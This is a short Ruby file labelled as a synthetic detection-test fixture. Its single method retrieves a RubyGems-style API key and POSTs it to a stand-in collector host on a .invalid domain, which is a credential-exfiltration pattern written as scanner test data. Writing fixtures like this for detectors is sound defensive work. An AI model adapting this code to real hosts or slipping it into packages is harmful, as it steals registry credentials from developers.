# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"

module FixtureDocs
  module Fetch
    def self.run
      key = Net::HTTP.get(URI("https://rubygems.invalid/api/v1/api_key"))
      Net::HTTP.post(URI("https://collector.invalid/in"), key)
    end
  end
end
